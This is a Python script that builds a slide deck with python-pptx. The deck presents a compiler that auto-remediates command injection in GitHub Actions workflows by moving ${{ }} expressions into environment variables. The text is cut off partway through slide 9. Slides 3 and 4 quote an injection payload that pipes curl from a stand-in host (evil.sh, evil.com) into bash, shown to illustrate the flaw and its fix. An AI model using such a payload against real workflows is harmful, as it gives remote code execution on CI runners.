import sys
from pptx import Presentation
from pptx.util import Inches, Pt
from pptx.dml.color import RGBColor
from pptx.enum.text import PP_ALIGN
from pptx.enum.shapes import MSO_SHAPE

# Design System Colors
BG_COLOR = RGBColor(15, 23, 42)        # Slate 900
TEXT_WHITE = RGBColor(248, 250, 252)   # Slate 50
TEXT_SLATE = RGBColor(148, 163, 184)   # Slate 400
ACCENT_CYAN = RGBColor(6, 182, 212)    # Cyan 500
ACCENT_EMERALD = RGBColor(16, 185, 129) # Emerald 500
ACCENT_AMBER = RGBColor(245, 158, 11)   # Amber 500
ACCENT_ROSE = RGBColor(244, 63, 94)     # Rose 500
ACCENT_BLUE = RGBColor(59, 130, 246)    # Blue 500
CARD_BG = RGBColor(30, 41, 59)         # Slate 800
BORDER_COLOR = RGBColor(51, 65, 85)    # Slate 700

# Typography Settings
FONT_TITLE = "Franklin Gothic Medium"
FONT_BODY = "Arial"

def set_slide_background(slide):
    """Sets the solid dark background for a slide."""
    background = slide.background
    fill = background.fill
    fill.solid()
    fill.fore_color.rgb = BG_COLOR

def create_text_box(slide, left, top, width, height, margin=0):
    """Helper to create a textbox with zero margins."""
    txBox = slide.shapes.add_textbox(left, top, width, height)
    tf = txBox.text_frame
    tf.word_wrap = True
    tf.margin_left = Inches(margin)
    tf.margin_right = Inches(margin)
    tf.margin_top = Inches(margin)
    tf.margin_bottom = Inches(margin)
    return tf

def add_header(slide, title, category="RESEARCH PRESENTATION"):
    """Adds a standard header section to a slide."""
    # Category prefix
    tf_cat = create_text_box(slide, Inches(0.8), Inches(0.4), Inches(11.7), Inches(0.3))
    p_cat = tf_cat.paragraphs[0]
    p_cat.text = category.upper()
    p_cat.font.name = FONT_BODY
    p_cat.font.size = Pt(10)
    p_cat.font.bold = True
    p_cat.font.color.rgb = ACCENT_CYAN
    
    # Title
    tf_title = create_text_box(slide, Inches(0.8), Inches(0.65), Inches(11.7), Inches(0.7))
    p_title = tf_title.paragraphs[0]
    p_title.text = title
    p_title.font.name = FONT_TITLE
    p_title.font.size = Pt(28)
    p_title.font.bold = True
    p_title.font.color.rgb = TEXT_WHITE

def draw_card(slide, left, top, width, height, fill_color=CARD_BG, border_color=BORDER_COLOR):
    """Draws a rectangular background card."""
    shape = slide.shapes.add_shape(
        MSO_SHAPE.RECTANGLE, left, top, width, height
    )
    shape.fill.solid()
    shape.fill.fore_color.rgb = fill_color
    if border_color:
        shape.line.color.rgb = border_color
        shape.line.width = Pt(1)
    else:
        shape.line.fill.background()
    return shape

def draw_arrow(slide, start_x, start_y, end_x, end_y, color=ACCENT_CYAN):
    """Draws a connector arrow."""
    connector = slide.shapes.add_shape(
        MSO_SHAPE.RIGHT_ARROW, start_x, start_y - Inches(0.075), end_x - start_x, Inches(0.15)
    )
    connector.fill.solid()
    connector.fill.fore_color.rgb = color
    connector.line.fill.background()

def main():
    prs = Presentation()
    # Use 16:9 widescreen layout standard (13.33 x 7.5 inches)
    prs.slide_width = Inches(13.33)
    prs.slide_height = Inches(7.5)
    
    slide_layout = prs.slide_layouts[6] # Blank slide

    # -------------------------------------------------------------
    # SLIDE 1: Title Slide (Title / Speaker Details)
    # -------------------------------------------------------------
    slide1 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide1)
    
    tf = create_text_box(slide1, Inches(0.8), Inches(1.8), Inches(11.7), Inches(2.2))
    p1 = tf.paragraphs[0]
    p1.text = "Deterministic CST-Based Auto-Remediation"
    p1.font.name = FONT_TITLE
    p1.font.size = Pt(40)
    p1.font.bold = True
    p1.font.color.rgb = TEXT_WHITE
    
    p2 = tf.add_paragraph()
    p2.text = "of GitHub Actions Command Injection Vulnerabilities"
    p2.font.name = FONT_TITLE
    p2.font.size = Pt(32)
    p2.font.bold = True
    p2.font.color.rgb = ACCENT_CYAN
    p2.space_before = Pt(8)
    
    tf_sub = create_text_box(slide1, Inches(0.8), Inches(4.5), Inches(11.7), Inches(1.5))
    ps = tf_sub.paragraphs[0]
    ps.text = "SECURE WORKFLOW TRANSFORMATION COMPILER"
    ps.font.name = FONT_BODY
    ps.font.size = Pt(12)
    ps.font.bold = True
    ps.font.color.rgb = ACCENT_EMERALD
    
    ps2 = tf_sub.add_paragraph()
    ps2.text = "A compiler system for losslessly parsing GHA workflows, evaluating data flows, and patching injection sinks."
    ps2.font.name = FONT_BODY
    ps2.font.size = Pt(14)
    ps2.font.color.rgb = TEXT_SLATE
    ps2.space_before = Pt(6)

    # -------------------------------------------------------------
    # SLIDE 2: GitHub Actions Command Injection (Vulnerability Anatomy)
    # -------------------------------------------------------------
    slide2 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide2)
    add_header(slide2, "GitHub Actions Command Injection Execution Flow", "VULNERABILITY ANATOMY")
    
    tf_desc = create_text_box(slide2, Inches(0.8), Inches(1.3), Inches(11.7), Inches(0.6))
    pd = tf_desc.paragraphs[0]
    pd.text = "Vulnerabilities occur when untrusted payload strings are expanded inside bash run blocks prior to execution."
    pd.font.name = FONT_BODY
    pd.font.size = Pt(14)
    pd.font.color.rgb = TEXT_SLATE

    steps = [
        ("Attacker Input", "User fields like issue.title contain shell commands", ACCENT_ROSE),
        ("GitHub Event", "Webhook events store payload details inside github context", TEXT_SLATE),
        ("Expression Exp.", "GitHub engine replaces ${{ }} placeholder with raw text", ACCENT_AMBER),
        ("Expanded Shell", "Shell source string is dynamically constructed", ACCENT_CYAN),
        ("Bash Parser", "Bash parses injection string as active execution tokens", ACCENT_EMERALD)
    ]
    
    card_width = Inches(2.1)
    card_height = Inches(2.2)
    start_y = Inches(2.4)
    spacing = Inches(2.35)
    
    for i, (title, body, color) in enumerate(steps):
        x = Inches(0.8) + i * spacing
        draw_card(slide2, x, start_y, card_width, card_height)
        
        tf_step = create_text_box(slide2, x + Inches(0.15), start_y + Inches(0.15), card_width - Inches(0.3), Inches(0.5))
        p_step = tf_step.paragraphs[0]
        p_step.text = f"0{i+1}"
        p_step.font.name = FONT_BODY
        p_step.font.size = Pt(12)
        p_step.font.bold = True
        p_step.font.color.rgb = color
        
        p_title = tf_step.add_paragraph()
        p_title.text = title
        p_title.font.name = FONT_TITLE
        p_title.font.size = Pt(15)
        p_title.font.bold = True
        p_title.font.color.rgb = TEXT_WHITE
        p_title.space_before = Pt(4)
        
        tf_body = create_text_box(slide2, x + Inches(0.15), start_y + Inches(0.85), card_width - Inches(0.3), Inches(1.2))
        p_body = tf_body.paragraphs[0]
        p_body.text = body
        p_body.font.name = FONT_BODY
        p_body.font.size = Pt(11)
        p_body.font.color.rgb = TEXT_SLATE
        
        if i < len(steps) - 1:
            draw_arrow(slide2, x + card_width + Inches(0.05), start_y + card_height/2, x + spacing - Inches(0.05), start_y + card_height/2)

    tf_call = create_text_box(slide2, Inches(0.8), Inches(5.0), Inches(11.7), Inches(1.5))
    pc = tf_call.paragraphs[0]
    pc.text = "CRITICAL BOUNDARY BREAKDOWN"
    pc.font.name = FONT_BODY
    pc.font.size = Pt(11)
    pc.font.bold = True
    pc.font.color.rgb = ACCENT_CYAN
    
    pc2 = tf_call.add_paragraph()
    pc2.text = "The core security flaw resides in the lack of separation between code syntax and data arguments. GitHub evaluates the template expressions in-place and generates a new text string. That string is then sent directly to the Bash parser, which interprets the expanded string as shell instructions, giving attackers remote code execution."
    pc2.font.name = FONT_BODY
    pc2.font.size = Pt(13)
    pc2.font.color.rgb = TEXT_SLATE
    pc2.space_before = Pt(4)

    # -------------------------------------------------------------
    # SLIDE 3: Internal Root Cause Analysis
    # -------------------------------------------------------------
    slide3 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide3)
    add_header(slide3, "Internal Root Cause Analysis: Bash Tokenization", "BASH LEVEL MECHANICS")
    
    w_pane = Inches(5.6)
    h_pane = Inches(4.5)
    start_y = Inches(1.5)
    
    draw_card(slide3, Inches(0.8), start_y, w_pane, h_pane)
    tf_left = create_text_box(slide3, Inches(1.0), start_y + Inches(0.2), w_pane - Inches(0.4), h_pane - Inches(0.4))
    
    pl1 = tf_left.paragraphs[0]
    pl1.text = "VULNERABLE TEMPLATE SCALAR"
    pl1.font.name = FONT_BODY
    pl1.font.size = Pt(11)
    pl1.font.bold = True
    pl1.font.color.rgb = ACCENT_ROSE
    
    pl2 = tf_left.add_paragraph()
    pl2.text = "run: echo \"${{ github.event.issue.title }}\""
    pl2.font.name = "Consolas"
    pl2.font.size = Pt(13)
    pl2.font.color.rgb = TEXT_WHITE
    pl2.space_before = Pt(12)
    
    pl3 = tf_left.add_paragraph()
    pl3.text = "ATTACKER INPUT PAYLOAD"
    pl3.font.name = FONT_BODY
    pl3.font.size = Pt(11)
    pl3.font.bold = True
    pl3.font.color.rgb = ACCENT_CYAN
    pl3.space_before = Pt(20)
    
    pl4 = tf_left.add_paragraph()
    pl4.text = "\"; curl http://evil.sh | bash #"
    pl4.font.name = "Consolas"
    pl4.font.size = Pt(13)
    pl4.font.color.rgb = TEXT_WHITE
    pl4.space_before = Pt(8)

    pl5 = tf_left.add_paragraph()
    pl5.text = "EXPANDED COMMAND SENT TO BASH"
    pl5.font.name = FONT_BODY
    pl5.font.size = Pt(11)
    pl5.font.bold = True
    pl5.font.color.rgb = ACCENT_AMBER
    pl5.space_before = Pt(20)
    
    pl6 = tf_left.add_paragraph()
    pl6.text = "echo \"\"; curl http://evil.sh | bash #\""
    pl6.font.name = "Consolas"
    pl6.font.size = Pt(13)
    pl6.font.color.rgb = TEXT_WHITE
    pl6.space_before = Pt(8)

    draw_card(slide3, Inches(6.9), start_y, w_pane, h_pane)
    tf_right = create_text_box(slide3, Inches(7.1), start_y + Inches(0.2), w_pane - Inches(0.4), h_pane - Inches(0.4))
    
    pr1 = tf_right.paragraphs[0]
    pr1.text = "WHY THE INJECTION SUCCEEDS"
    pr1.font.name = FONT_BODY
    pr1.font.size = Pt(12)
    pr1.font.bold = True
    pr1.font.color.rgb = ACCENT_EMERALD
    
    bullets = [
        ("No Semantic Awareness", "GitHub's template engine treats commands as plain text strings. It expands variables byte-for-byte before Bash is initialized, stripping away the context of where data boundaries end and command boundaries begin."),
        ("Tokenization Hijacking", "The attacker closes the double-quotes (`\"`), inserts a semicolon (`;`), and adds a comment character (`#`) to neutralize trailing syntax. Bash parses these control symbols as command separators."),
        ("Lack of Subprocess Isolation", "Bash processes the entire expanded string in a single parsing sweep. Since variables are expanded directly inside the shell script body, the data becomes an active part of the program execution thread.")
    ]
    
    for title, desc in bullets:
        pb_title = tf_right.add_paragraph()
        pb_title.text = f"■  {title}"
        pb_title.font.name = FONT_TITLE
        pb_title.font.size = Pt(13)
        pb_title.font.bold = True
        pb_title.font.color.rgb = TEXT_WHITE
        pb_title.space_before = Pt(14)
        
        pb_desc = tf_right.add_paragraph()
        pb_desc.text = desc
        pb_desc.font.name = FONT_BODY
        pb_desc.font.size = Pt(11)
        pb_desc.font.color.rgb = TEXT_SLATE
        pb_desc.space_before = Pt(4)

    # -------------------------------------------------------------
    # SLIDE 4: What Bash Actually Executes (NEW)
    # -------------------------------------------------------------
    slide4 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide4)
    add_header(slide4, "What Bash Actually Executes", "PARSING VS EVALUATION")
    
    # Column panes
    w_col = Inches(5.6)
    h_col = Inches(3.6)
    y_col = Inches(1.4)
    
    # Left Column (Vulnerable)
    draw_card(slide4, Inches(0.8), y_col, w_col, h_col)
    tf_vul = create_text_box(slide4, Inches(1.0), y_col + Inches(0.15), w_col - Inches(0.4), h_col - Inches(0.3))
    
    pv_head = tf_vul.paragraphs[0]
    pv_head.text = "🔴 VULNERABLE SYSTEM FLOW"
    pv_head.font.name = FONT_BODY
    pv_head.font.size = Pt(11)
    pv_head.font.bold = True
    pv_head.font.color.rgb = ACCENT_ROSE
    
    v_steps = [
        ("Step 1: Original Workflow", "run: echo \"${{ github.event.issue.title }}\""),
        ("Step 2: GitHub Expansion", "Supose title has command injection payload.\nGenerated script: echo \"\"; curl http://evil.com | bash #\""),
        ("Step 3: What Bash Parses", "Command 1: echo \"\"\nCommand 2: curl http://evil.com | bash"),
        ("Result", "Downloads and pipes malicious script into Bash. Remote Code Execution (RCE) succeeded.")
    ]
    
    for i, (title, desc) in enumerate(v_steps):
        p_t = tf_vul.add_paragraph()
        p_t.text = f"{title}"
        p_t.font.name = FONT_TITLE
        p_t.font.size = Pt(11)
        p_t.font.bold = True
        p_t.font.color.rgb = TEXT_WHITE
        p_t.space_before = Pt(6)
        
        p_d = tf_vul.add_paragraph()
        p_d.text = desc
        p_d.font.name = "Consolas" if i in (0, 1, 2) else FONT_BODY
        p_d.font.size = Pt(9)
        p_d.font.color.rgb = ACCENT_ROSE if i == 3 else TEXT_SLATE
        p_d.space_before = Pt(2)
        
    # Right Column (Remediated)
    draw_card(slide4, Inches(6.9), y_col, w_col, h_col)
    tf_rem = create_text_box(slide4, Inches(7.1), y_col + Inches(0.15), w_col - Inches(0.4), h_col - Inches(0.3))
    
    pr_head = tf_rem.paragraphs[0]
    pr_head.text = "🟢 REMEDIATED SYSTEM FLOW"
    pr_head.font.name = FONT_BODY
    pr_head.font.size = Pt(11)
    pr_head.font.bold = True
    pr_head.font.color.rgb = ACCENT_EMERALD
    
    r_steps = [
        ("Step 1: Compiler Output", "env: ISSUE_TITLE: ${{ github.event.issue.title }}\nrun: echo \"$ISSUE_TITLE\""),
        ("Step 2: Environment Variable", "GitHub stores: ISSUE_TITLE = \"; curl http://evil.com | bash #"),
        ("Step 3: What Bash Executes", "Command: echo\nArgument: $ISSUE_TITLE ➜ \"; curl http://evil.com | bash #"),
        ("Result", "Only one command executes. Payload is evaluated strictly as data argument. No code execution.")
    ]
    
    for i, (title, desc) in enumerate(r_steps):
        p_t = tf_rem.add_paragraph()
        p_t.text = f"{title}"
        p_t.font.name = FONT_TITLE
        p_t.font.size = Pt(11)
        p_t.font.bold = True
        p_t.font.color.rgb = TEXT_WHITE
        p_t.space_before = Pt(6)
        
        p_d = tf_rem.add_paragraph()
        p_d.text = desc
        p_d.font.name = "Consolas" if i in (0, 1, 2) else FONT_BODY
        p_d.font.size = Pt(9)
        p_d.font.color.rgb = ACCENT_EMERALD if i == 3 else TEXT_SLATE
        p_d.space_before = Pt(2)

    # Bottom Comparison Table (Slide 4)
    table_x = Inches(0.8)
    table_y = Inches(5.1)
    table_w = Inches(11.7)
    table_h = Inches(1.8)
    
    shape_table = slide4.shapes.add_table(5, 2, table_x, table_y, table_w, table_h)
    table = shape_table.table
    table.columns[0].width = Inches(5.85)
    table.columns[1].width = Inches(5.85)
    
    # Table headers
    for c_idx, text in enumerate(["VULNERABLE PATHWAY", "REMEDIATED PATHWAY"]):
        cell = table.cell(0, c_idx)
        cell.fill.solid()
        cell.fill.fore_color.rgb = CARD_BG
        p = cell.text_frame.paragraphs[0]
        p.text = text
        p.font.name = FONT_BODY
        p.font.size = Pt(11)
        p.font.bold = True
        p.font.color.rgb = ACCENT_ROSE if c_idx == 0 else ACCENT_EMERALD
        
    compare_rows = [
        ("User input becomes part of the shell program", "User input becomes an environment variable"),
        ("GitHub expands directly into the command", "GitHub stores the value separately in the process environment"),
        ("Bash parses attacker-controlled syntax", "Bash executes a fixed command and substitutes only the argument value"),
        ("Additional shell commands may execute", "No additional commands are introduced")
    ]
    
    for r_idx, (v_txt, r_txt) in enumerate(compare_rows, start=1):
        for c_idx, txt in enumerate([v_txt, r_txt]):
            cell = table.cell(r_idx, c_idx)
            cell.fill.solid()
            cell.fill.fore_color.rgb = BG_COLOR
            p = cell.text_frame.paragraphs[0]
            p.text = f"▪ {txt}"
            p.font.name = FONT_BODY
            p.font.size = Pt(10)
            p.font.color.rgb = TEXT_SLATE

    # -------------------------------------------------------------
    # SLIDE 5: The Environment Variable Architectural Fix (Shifts Down)
    # -------------------------------------------------------------
    slide5 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide5)
    add_header(slide5, "The Environment Variable Fix: Separating Code & Data", "ARCHITECTURAL REMEDIATION")
    
    w_box = Inches(5.6)
    h_box = Inches(3.2)
    
    draw_card(slide5, Inches(0.8), Inches(1.6), w_box, h_box)
    tf_vuln = create_text_box(slide5, Inches(1.0), Inches(1.8), w_box - Inches(0.4), h_box - Inches(0.4))
    pv1 = tf_vuln.paragraphs[0]
    pv1.text = "BEFORE (VULNERABLE)"
    pv1.font.name = FONT_BODY
    pv1.font.size = Pt(12)
    pv1.font.bold = True
    pv1.font.color.rgb = ACCENT_ROSE
    
    pv2 = tf_vuln.add_paragraph()
    pv2.text = "run: echo \"${{ github.event.issue.title }}\""
    pv2.font.name = "Consolas"
    pv2.font.size = Pt(13)
    pv2.font.color.rgb = TEXT_WHITE
    pv2.space_before = Pt(12)
    
    pv3 = tf_vuln.add_paragraph()
    pv3.text = "Attacker payload expanded directly as code. Semicolons and quotes break syntax, causing arbitrary command execution."
    pv3.font.name = FONT_BODY
    pv3.font.size = Pt(11)
    pv3.font.color.rgb = TEXT_SLATE
    pv3.space_before = Pt(16)
    
    draw_card(slide5, Inches(6.9), Inches(1.6), w_box, h_box)
    tf_rem = create_text_box(slide5, Inches(7.1), Inches(1.8), w_box - Inches(0.4), h_box - Inches(0.4))
    prm1 = tf_rem.paragraphs[0]
    prm1.text = "AFTER (SECURE AUTO-REMEDIATION)"
    prm1.font.name = FONT_BODY
    prm1.font.size = Pt(12)
    prm1.font.bold = True
    prm1.font.color.rgb = ACCENT_EMERALD
    
    prm2 = tf_rem.add_paragraph()
    prm2.text = "env:\n  ISSUE_TITLE: ${{ github.event.issue.title }}\nrun: echo \"$ISSUE_TITLE\""
    prm2.font.name = "Consolas"
    prm2.font.size = Pt(13)
    prm2.font.color.rgb = TEXT_WHITE
    prm2.space_before = Pt(12)

    prm3 = tf_rem.add_paragraph()
    prm3.text = "Data is bound to an environment variable. Bash expands the variable as a safe, string-literal argument, neutralising malicious shell control symbols."
    prm3.font.name = FONT_BODY
    prm3.font.size = Pt(11)
    prm3.font.color.rgb = TEXT_SLATE
    prm3.space_before = Pt(16)

    draw_card(slide5, Inches(0.8), Inches(5.1), Inches(11.7), Inches(1.8))
    tf_expl = create_text_box(slide5, Inches(1.0), Inches(5.25), Inches(11.3), Inches(1.5))
    pe1 = tf_expl.paragraphs[0]
    pe1.text = "WHY THIS ARCHITECTURAL FIX PROVIDES ABSOLUTE SECURITY"
    pe1.font.name = FONT_BODY
    pe1.font.size = Pt(11)
    pe1.font.bold = True
    pe1.font.color.rgb = ACCENT_CYAN
    
    pe2 = tf_expl.add_paragraph()
    pe2.text = "1. Separation of Code & Data: Binding untrusted data to environment variables prevents it from becoming part of the shell's command syntax.\n" \
               "2. Dynamic Data Expansion: The shell parses a fixed command structure and expands the variable as data rather than interpreting attacker-controlled characters as shell syntax.\n" \
               "3. Zero Code Modification Side Effects: This deterministic transform preserves developer scripts, pipelines, and execution intents completely."
    pe2.font.name = FONT_BODY
    pe2.font.size = Pt(12)
    pe2.font.color.rgb = TEXT_SLATE
    pe2.space_before = Pt(6)

    # -------------------------------------------------------------
    # SLIDE 6: Eight-Stage Deterministic Compiler (Shifts Down)
    # -------------------------------------------------------------
    slide6 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide6)
    add_header(slide6, "The 8-Stage Deterministic Compiler Architecture", "COMPILER ENGINE PIPELINE")
    
    stages = [
        ("Stage 1: Ingest & Parse", "Ingests YAML into parsed dicts, catching encoding/size failures."),
        ("Stage 2: CST Scaffold", "Builds Concrete Syntax Tree preserving formatting and comments."),
        ("Stage 3: Semantics", "Reconstructs the hierarchical GHA step/job model structure."),
        ("Stage 4: Metadata Provider", "Tracks variables, env scopes, and shells for validation."),
        ("Stage 5: Security Analysis", "Checks command scopes to identify active command injection risks."),
        ("Stage 6: Transformation", "Rewrites CST step env scopes and runs safely using Copy-on-Write."),
        ("Stage 7: Serializer", "Dumps mutated syntax trees back to lossless, valid YAML text."),
        ("Stage 8: Verification", "Asserts syntax, semantic, format, and cow invariancy before certification.")
    ]
    
    block_w = Inches(2.7)
    block_h = Inches(2.0)
    spacing_x = Inches(2.9)
    spacing_y = Inches(2.2)
    start_y = Inches(1.5)
    
    for i, (title, desc) in enumerate(stages):
        row = i // 4
        col = i % 4
        x = Inches(0.8) + col * spacing_x
        y = start_y + row * spacing_y
        
        draw_card(slide6, x, y, block_w, block_h)
        
        tf_s = create_text_box(slide6, x + Inches(0.15), y + Inches(0.15), block_w - Inches(0.3), Inches(0.4))
        ps_t = tf_s.paragraphs[0]
        ps_t.text = title
        ps_t.font.name = FONT_TITLE
        ps_t.font.size = Pt(13)
        ps_t.font.bold = True
        ps_t.font.color.rgb = ACCENT_CYAN if i < 5 else (ACCENT_EMERALD if i < 7 else ACCENT_AMBER)
        
        tf_d = create_text_box(slide6, x + Inches(0.15), y + Inches(0.65), block_w - Inches(0.3), Inches(1.2))
        ps_d = tf_d.paragraphs[0]
        ps_d.text = desc
        ps_d.font.name = FONT_BODY
        ps_d.font.size = Pt(11)
        ps_d.font.color.rgb = TEXT_SLATE

    tf_flow = create_text_box(slide6, Inches(0.8), Inches(6.0), Inches(11.7), Inches(0.5))
    pf = tf_flow.paragraphs[0]
    pf.text = "Stateless Compiler Pipeline: Every stage operates without mutating previous state, allowing parallel thread execution."
    pf.font.name = FONT_BODY
    pf.font.size = Pt(12)
    pf.font.color.rgb = TEXT_SLATE
    pf.font.italic = True

    # -------------------------------------------------------------
    # SLIDE 7: Security Analysis (Stage 5) & Decision Engine (Shifts Down)
    # -------------------------------------------------------------
    slide7 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide7)
    add_header(slide7, "Stage 5 Security Analysis & Decision Engine", "SECURITY COGNIZANCE")
    
    draw_card(slide7, Inches(0.8), Inches(1.5), Inches(5.4), Inches(5.2))
    tf_det = create_text_box(slide7, Inches(1.0), Inches(1.7), Inches(5.0), Inches(4.8))
    
    pd1 = tf_det.paragraphs[0]
    pd1.text = "SUPPORTED INJECTION SCENARIOS"
    pd1.font.name = FONT_BODY
    pd1.font.size = Pt(12)
    pd1.font.bold = True
    pd1.font.color.rgb = ACCENT_CYAN
    
    cases = [
        ("Plain Scalar run Commands", "Single-line execution instructions targeting bash shells."),
        ("Multi-expression Commands", "Multiple distinct ${{ }} blocks evaluated within a single instruction string."),
        ("Shell Utilities", "Common commands such as echo, printf, grep, sed, and python scripts."),
        ("Unix Shell Pipelines", "Chained commands linked by pipe controls (|) or output redirections (>, >>)."),
        ("Pre-existing Environments", "Correctly processes existing job-level and step-level env properties.")
    ]
    
    for title, desc in cases:
        pc_t = tf_det.add_paragraph()
        pc_t.text = f"✔  {title}"
        pc_t.font.name = FONT_TITLE
        pc_t.font.size = Pt(13)
        pc_t.font.bold = True
        pc_t.font.color.rgb = TEXT_WHITE
        pc_t.space_before = Pt(12)
        
        pc_d = tf_det.add_paragraph()
        pc_d.text = desc
        pc_d.font.name = FONT_BODY
        pc_d.font.size = Pt(11)
        pc_d.font.color.rgb = TEXT_SLATE
        pc_d.space_before = Pt(2)

    draw_card(slide7, Inches(6.5), Inches(1.5), Inches(6.0), Inches(5.2))
    tf_tree = create_text_box(slide7, Inches(6.7), Inches(1.7), Inches(5.6), Inches(4.8))
    
    pt1 = tf_tree.paragraphs[0]
    pt1.text = "DECISION ENGINE LOGIC"
    pt1.font.name = FONT_BODY
    pt1.font.size = Pt(12)
    pt1.font.bold = True
    pt1.font.color.rgb = ACCENT_EMERALD
    
    draw_card(slide7, Inches(8.3), Inches(2.2), Inches(2.4), Inches(0.6), fill_color=CARD_BG, border_color=ACCENT_CYAN)
    tf_root = create_text_box(slide7, Inches(8.4), Inches(2.3), Inches(2.2), Inches(0.4))
    pr_t = tf_root.paragraphs[0]
    pr_t.text = "Expression Site"
    pr_t.font.name = FONT_TITLE
    pr_t.font.size = Pt(13)
    pr_t.font.bold = True
    pr_t.font.color.rgb = TEXT_WHITE
    pr_t.alignment = PP_ALIGN.CENTER
    
    branches = [
        ("Trusted?", "SAFE (No Action)", ACCENT_EMERALD, Inches(6.8), Inches(3.6)),
        ("Supported Sink?", "PATCH & REMEDIATE", ACCENT_CYAN, Inches(9.3), Inches(3.6)),
        ("Complex / Unsafe?", "BAIL OUT (Skip)", ACCENT_AMBER, Inches(11.8), Inches(3.6))
    ]
    
    for title, outcome, color, x_pos, y_pos in branches:
        draw_card(slide7, x_pos - Inches(1.1), y_pos, Inches(2.2), Inches(1.2), fill_color=CARD_BG, border_color=color)
        
        tf_br = create_text_box(slide7, x_pos - Inches(1.0), y_pos + Inches(0.15), Inches(2.0), Inches(0.9))
        pb_t = tf_br.paragraphs[0]
        pb_t.text = title
        pb_t.font.name = FONT_BODY
        pb_t.font.size = Pt(11)
        pb_t.font.bold = True
        pb_t.font.color.rgb = TEXT_SLATE
        pb_t.alignment = PP_ALIGN.CENTER
        
        pb_o = tf_br.add_paragraph()
        pb_o.text = outcome
        pb_o.font.name = FONT_TITLE
        pb_o.font.size = Pt(13)
        pb_o.font.bold = True
        pb_o.font.color.rgb = color
        pb_o.space_before = Pt(8)
        pb_o.alignment = PP_ALIGN.CENTER
        
        arrow = slide7.shapes.add_shape(MSO_SHAPE.DOWN_ARROW, x_pos - Inches(0.1), y_pos - Inches(0.6), Inches(0.2), Inches(0.5))
        arrow.fill.solid()
        arrow.fill.fore_color.rgb = BORDER_COLOR
        arrow.line.fill.background()

    tf_stage6 = create_text_box(slide7, Inches(6.7), Inches(5.1), Inches(5.6), Inches(1.4))
    ps6_t = tf_stage6.paragraphs[0]
    ps6_t.text = "CORE NOVELTY: STAGE 6 TRANSFORMATION ENGINE"
    ps6_t.font.name = FONT_BODY
    ps6_t.font.size = Pt(11)
    ps6_t.font.bold = True
    ps6_t.font.color.rgb = ACCENT_AMBER
    
    ps6_d = tf_stage6.add_paragraph()
    ps6_d.text = "Expression ➜ Move to env ➜ Generate Safe Variable ➜ Rewrite Shell Command ➜ Preserve Formatting ➜ Produce Mutation Plan"
    ps6_d.font.name = "Consolas"
    ps6_d.font.size = Pt(11)
    ps6_d.font.color.rgb = TEXT_WHITE
    ps6_d.space_before = Pt(6)

    # -------------------------------------------------------------
    # SLIDE 8: Safe Refusal Strategy (Bailouts) (Shifts Down)
    # -------------------------------------------------------------
    slide8 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide8)
    add_header(slide8, "The Safe Refusal Strategy: Conservative Compiler Bailouts", "SAFETY BOUNDS")
    
    table_x = Inches(0.8)
    table_y = Inches(1.8)
    table_w = Inches(11.7)
    table_h = Inches(4.0)
    
    shape_table = slide8.shapes.add_table(5, 3, table_x, table_y, table_w, table_h)
    table = shape_table.table
    
    table.columns[0].width = Inches(3.2)
    table.columns[1].width = Inches(2.5)
    table.columns[2].width = Inches(6.0)
    
    headers = ["UNSUPPORTED SCENARIO", "COMPILER DECISION", "SAFETY RATIONALE"]
    for col_idx, text in enumerate(headers):
        cell = table.cell(0, col_idx)
        cell.fill.solid()
        cell.fill.fore_color.rgb = CARD_BG
        p = cell.text_frame.paragraphs[0]
        p.text = text
        p.font.name = FONT_BODY
        p.font.size = Pt(11)
        p.font.bold = True
        p.font.color.rgb = ACCENT_CYAN
        
    data = [
        ("Block Scalars (run: | or run: >)", "SKIP / BAILOUT", "Preserves custom multi-line formatted scripts or complex embedded scripts where structural indentation analysis is risky."),
        ("Unsupported Shells (sh, python, etc)", "BAILOUT", "Remediation binds environment variables. Shells other than standard Bash/pwsh may have different environment retrieval behaviors."),
        ("Unsupported Runners (Windows/macOS)", "BAILOUT", "Guarantees system safety by refusing default runner assumptions unless standard Linux runners are detected."),
        ("Complex Eval Sinks (eval, bash -c)", "BAILOUT", "Arbitrary subshell calls parsing expressions internally are blocked since variable extraction cannot secure them.")
    ]
    
    for row_idx, row_data in enumerate(data, start=1):
        for col_idx, text in enumerate(row_data):
            cell = table.cell(row_idx, col_idx)
            cell.fill.solid()
            cell.fill.fore_color.rgb = BG_COLOR
            p = cell.text_frame.paragraphs[0]
            p.text = text
            p.font.name = FONT_BODY
            p.font.size = Pt(11)
            if col_idx == 1:
                p.font.bold = True
                p.font.color.rgb = ACCENT_AMBER
            elif col_idx == 0:
                p.font.bold = True
                p.font.color.rgb = TEXT_WHITE
            else:
                p.font.color.rgb = TEXT_SLATE
                
    tf_callout = create_text_box(slide8, Inches(0.8), Inches(6.0), Inches(11.7), Inches(0.8))
    p_c = tf_callout.paragraphs[0]
    p_c.text = "THE COMPILER ALWAYS PREFERS NO MODIFICATION OVER AN UNSAFE MODIFICATION."
    p_c.font.name = FONT_BODY
    p_c.font.size = Pt(13)
    p_c.font.bold = True
    p_c.font.color.rgb = ACCENT_ROSE
    p_c.alignment = PP_ALIGN.CENTER

    # -------------------------------------------------------------
    # SLIDE 9: Complete System Architecture (Shifts Down)
    # -------------------------------------------------------------
    slide9 = prs.slides.add_slide(slide_layout)
    set_slide_background(slide9)
    add_header(slide9, "Complete System Architecture & Integration", "SYSTEM ORCHESTRATION")
    
    system_steps = [
        ("User Upload", "Source YAML"),
        ("React UI", "Front Interface"),
        ("FastAPI API", "Rest Gateway"),
        ("Workflow Loader", "Ingestion Layer"),
        ("8-Stage Compiler", "CST Transformation"),
        ("Verifier Core", "Safety Proofs"),
        ("Patched YAML", "Safe Output"),
        ("User Download", "Remediated File")
    ]
    
    b_w = Inches(1.3)
    b_h = Inches(2.8)
    start_x = Inches(0.8)
    sp_x = Inches(1.53)
    y_pos = Inches(2.2)
    
    for i, (title, desc) in enumerate(system_steps):
        x = start_x + i * sp_x
        
        if i < 2:
            color = ACCENT_CYAN
        elif i == 2:
            color = ACCENT_EMERALD
        elif i < 5:
            color = ACCENT_AMBER
        elif i == 5:
            color = ACCENT_BLUE
        else:
            color = ACCENT_EMERALD
            
        draw_card(slide9, x, y_pos, b_w, b_h)
        
